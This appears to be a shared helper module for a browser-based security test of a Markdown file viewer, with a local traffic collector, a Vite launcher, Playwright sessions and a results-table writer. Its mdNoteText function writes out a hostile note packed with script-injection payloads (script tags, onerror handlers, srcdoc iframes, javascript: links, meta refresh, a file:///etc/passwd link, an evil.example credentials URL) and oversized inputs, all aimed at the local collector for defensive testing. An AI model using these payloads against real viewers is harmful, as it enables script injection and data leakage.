// Shared parts of the file-viewer seal proof: the collector (counts every HTTP request, TCP connection and UDP packet), the app's own Vite server,
// the browser start (a launched server and a connected browser, as the other meters do), the .md note of the hostile row, and the result table.
import { spawn } from "node:child_process";
import { createServer } from "node:http";
import { createSocket } from "node:dgram";

export const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
export const withTimeout = (p, ms, label = "timeout") => Promise.race([p, sleep(ms).then(() => { throw new Error(label); })]);

/** A collector on 127.0.0.1 that counts every HTTP request, TCP connection and UDP packet it gets. */
export async function startCollector() {
  const collector = { reqs: [], conns: 0, udp: 0 };
  const httpServer = createServer((req, res) => {
    collector.reqs.push({ url: req.url ?? "", method: req.method, cookie: !!req.headers.cookie, origin: req.headers.origin ?? null });
    res.writeHead(200, { "content-type": "text/plain", "access-control-allow-origin": "*" });
    res.end("collector");
  });
  httpServer.on("connection", () => collector.conns++);
  httpServer.on("upgrade", (req, sock) => {
    collector.reqs.push({ url: req.url ?? "", method: "UPGRADE" });
    sock.destroy();
  });
  const udpServer = createSocket("udp4");
  udpServer.on("message", () => collector.udp++);
  await new Promise((r) => httpServer.listen(0, "127.0.0.1", r));
  await new Promise((r) => udpServer.bind(0, "127.0.0.1", r));
  return { collector, url: `http://127.0.0.1:${httpServer.address().port}`, udp: udpServer.address().port, close: () => { httpServer.close(); udpServer.close(); } };
}

/** The app's own Vite server (HMR off by the config) on a port; answers `.url` for the probe page. */
export async function startVite({ root, port, config, probePath, join }) {
  const child = spawn(process.execPath, [join(root, "node_modules/vite/bin/vite.js"), root, "--config", config, "--port", String(port), "--strictPort", "--host", "127.0.0.1"], {
    cwd: root, stdio: ["ignore", "pipe", "pipe"], env: { ...process.env, BROWSER: "none" },
  });
  let log = "";
  child.stdout.on("data", (d) => (log += d));
  child.stderr.on("data", (d) => (log += d));
  const stop = () => new Promise((resolveStop) => {
    if (child.exitCode !== null || child.signalCode) return resolveStop();
    child.once("exit", () => resolveStop());
    child.kill("SIGTERM");
    setTimeout(() => child.kill("SIGKILL"), 5000).unref();
  });
  const url = `http://127.0.0.1:${port}${probePath}`;
  for (let i = 0; i < 300; i++) {
    if (child.exitCode !== null) throw new Error(`vite exited early:\n${log}`);
    try { if ((await fetch(url)).ok) return { url, origin: `http://127.0.0.1:${port}`, stop }; } catch { /* not yet */ }
    await sleep(200);
  }
  await stop();
  throw new Error(`vite did not answer at ${url}:\n${log}`);
}

export const NEW_PAGE_OBS = () => ({ dialogs: [], popups: [], downloads: [], mainNavs: [], crashed: false, csp: 0, consoleErrors: [] });

/** What a page showed or did is noted in `obs`: dialogs (dismissed), windows, downloads, navigations of the main frame, a crash, CSP notices, console errors. */
function watchPage(page, context, obs) {
  page.on("dialog", (d) => { obs.dialogs.push(d.type()); d.dismiss().catch(() => {}); });
  context.on("page", (p) => { if (p !== page) obs.popups.push(p.url() || "(blank)"); });
  page.on("download", (d) => obs.downloads.push(d.suggestedFilename()));
  page.on("framenavigated", (f) => { if (f === page.mainFrame()) obs.mainNavs.push(f.url()); });
  page.on("crash", () => (obs.crashed = true));
  page.on("console", (m) => {
    const t = m.text();
    if (/content security policy|refused to|violat|blocked/i.test(t)) obs.csp++;
    if (m.type() === "error") obs.consoleErrors.push(t.slice(0, 160));
  });
}

/** "chromium" is the full Chromium build in new headless mode (what a person runs); "chromium-shell" is Playwright's headless shell (a stripped build). */
const engineOf = (pw, label) => ({ bt: pw[label === "chromium-shell" ? "chromium" : label], channel: label === "chromium" ? "chromium" : "" });

/** One browser: a launched server and a connected browser, one page, and what the page showed or did. */
export async function newSession(pw, label) {
  const { bt, channel } = engineOf(pw, label);
  const server = await bt.launchServer({ headless: true, ...(channel ? { channel } : {}) });
  const browser = await bt.connect(server.wsEndpoint());
  const context = await browser.newContext({ viewport: { width: 1100, height: 800 }, acceptDownloads: true, permissions: [] });
  const page = await context.newPage();
  const obs = NEW_PAGE_OBS();
  watchPage(page, context, obs);
  const kill = async () => {
    const pid = server.process()?.pid;
    await Promise.race([server.close().catch(() => {}), sleep(5000)]);
    if (pid) { try { process.kill(pid, "SIGKILL"); } catch { /* gone */ } }
  };
  return { server, browser, context, page, obs, kill };
}

/** The hostile .md notes of the md rows; `collector` and `app` are the two addresses the note tries to reach. */
export function mdNoteText(which, collector, app) {
  if (which === "mdbig") return "[".repeat(1_000_000);
  if (which === "mdnest") return ">".repeat(5000) + " deep";
  const c = (t) => `${collector}/?row=md&t=${t}`;
  return [
    "# Hostile note", "",
    `<script>fetch("${c("script")}");parent.document.title="x";top.location="${c("toploc")}"</script>`, "",
    `<img src="${c("img")}" onerror="fetch('${c("onerror")}')">`, "",
    `<iframe src="${c("iframe")}"></iframe>`, "",
    `<iframe srcdoc="<script>fetch('${c("srcdoc")}')</script>"></iframe>`, "",
    `<iframe src="${app}__hostile/md-iframe"></iframe>`, "",
    `<link rel="stylesheet" href="${c("css")}"><style>@import url(${c("import")});body{background:url(${c("bg")})}</style>`, "",
    `<meta http-equiv="refresh" content="0;url=${c("refresh")}">`, "",
    `<form action="${c("form")}" method="post"><input type="submit" id="evilform"></form>`, "",
    `<a id="rawa" href="${c("rawa")}" target="_top">raw anchor</a> <a href="javascript:fetch('${c("jsraw")}')">js raw</a>`, "",
    `<video src="${c("video")}"></video><object data="${c("object")}"></object><embed src="${c("embed")}">`, "",
    `[js](javascript:fetch('${c("jslink")}')) [data](data:text/html,<script>1</script>) [file](file:///etc/passwd) [creds](https://user:pw@evil.example/) [ok](https://ok.example/)`,
    "", `[tocollector](${c("mdlink")}) [toapp](${app}__hostile/md-link) [jump](#hostile-note)`,
    "", `![remote](${c("mdimg")}) ![remote2](${app}__hostile/md-img) ![data](data:image/svg+xml,<svg xmlns="http://www.w3.org/2000/svg"/>)`,
    "", "[[Page|label]] and ![[embed.png]]", "", "> [!note] A callout", "> body", "",
    "| a | b |", "|---|---|", "| 1 | <img src=x onerror=1> |",
  ].join("\n");
}

export const escCell = (t) => String(t).replace(/\|/g, "\\|").replace(/\n/g, " ");

/** The result table as markdown: one section per browser, the totals, the FAIL rows. */
export function resultTable({ title, rowsOut, browsers, meta, header }) {
  let md = `${title}${header}\n`;
  for (const name of browsers) {
    const mine = rowsOut.filter((r) => r.browser === name);
    const pass = mine.filter((r) => r.verdict === "PASS").length;
    md += `## ${name} ${meta[name] ?? ""}: ${pass} PASS, ${mine.length - pass} FAIL of ${mine.length}\n\n| row | what it tried | what happened | |\n|---|---|---|---|\n`;
    for (const r of mine) md += `| ${r.row} | ${escCell(r.tried)} | ${escCell(r.happened)} | ${r.verdict} |\n`;
    md += "\n";
  }
  const fails = rowsOut.filter((r) => r.verdict === "FAIL");
  const per = (b) => { const m = rowsOut.filter((r) => r.browser === b); return `${b}: ${m.filter((r) => r.verdict === "PASS").length} PASS / ${m.filter((r) => r.verdict === "FAIL").length} FAIL`; };
  md += `## Totals\n\n${browsers.map(per).join("; ")}\n\n`;
  md += fails.length ? `FAIL rows:\n${fails.map((f) => `- ${f.browser} ${f.row} ${f.tried}: ${f.happened}`).join("\n")}\n` : "No FAIL rows.\n";
  return { md, fails };
}
